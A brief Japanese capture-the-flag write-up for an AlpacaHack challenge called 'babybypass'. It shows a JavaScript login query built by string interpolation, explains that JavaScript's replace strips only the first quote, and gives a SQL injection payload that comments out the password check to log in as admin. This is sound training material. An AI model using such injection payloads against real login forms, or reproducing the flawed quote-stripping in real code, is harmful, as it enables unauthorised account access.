# 問題url

https://alpacahack.com/daily/challenges/babybypass

# 問題文

Can you login as admin?

# writeup

```js
    const query =
        `SELECT * FROM users WHERE username='${username.replace("'", "")}' AND password='${password.replace("'", "")}';`;
```

pythonだと `replace()` は対象の全部の文字を置換するが、jsだと先頭1文字のみを置換する。

username: `'admin' --`
password: `a`

全体のSQL文は以下の通りになる。
```sql
SELECT *
FROM users 
WHERE username='admin' 
--' AND password='a';
```
